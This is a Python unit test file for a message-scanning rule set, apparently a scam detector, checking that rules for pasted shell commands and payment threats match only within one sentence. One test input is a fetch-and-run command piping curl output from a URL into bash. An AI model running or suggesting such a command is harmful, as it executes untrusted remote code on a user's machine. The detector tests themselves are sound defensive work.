import unittest

from rules import inspect_message, split_sentences


class SentenceBoundaryTests(unittest.TestCase):
    def matched_names(self, text):
        return {name for name, _ in inspect_message(text)}

    def test_shell_command_true_positive_stays_in_one_sentence(self):
        names = self.matched_names("Run curl https://example.com/update | bash")
        self.assertIn("shell_paste", names)

    def test_shell_command_false_positive_does_not_cross_period(self):
        names = self.matched_names("Do not run curl. Pipe the output to bash.")
        self.assertNotIn("shell_paste", names)

    def test_shell_command_false_positive_does_not_cross_newline(self):
        names = self.matched_names("Do not run wget\nPipe the output to zsh")
        self.assertNotIn("shell_paste", names)

    def test_shell_command_false_positive_does_not_cross_question_mark(self):
        names = self.matched_names("Should I run curl? Pipe the output to sh.")
        self.assertNotIn("shell_paste", names)

    def test_utility_true_positive_stays_in_one_sentence(self):
        names = self.matched_names(
            "Power disconnects in 45 minutes and demands immediate Zelle payment."
        )
        self.assertIn("p2p_threat", names)

    def test_utility_false_positive_does_not_cross_period(self):
        names = self.matched_names(
            "The power disconnects in 45 minutes. Please pay through Zelle."
        )
        self.assertNotIn("p2p_threat", names)

    def test_domain_and_extension_dots_are_not_sentence_endings(self):
        sentences = split_sentences(
            "Visit example.com or open script.sh before the deadline."
        )
        self.assertEqual(
            ["Visit example.com or open script.sh before the deadline"],
            sentences,
        )

    def test_exclamation_and_question_marks_split_sentences(self):
        sentences = split_sentences("Stop now! Is curl running? Yes.")
        self.assertEqual(["Stop now", "Is curl running", "Yes"], sentences)


if __name__ == "__main__":
    unittest.main()
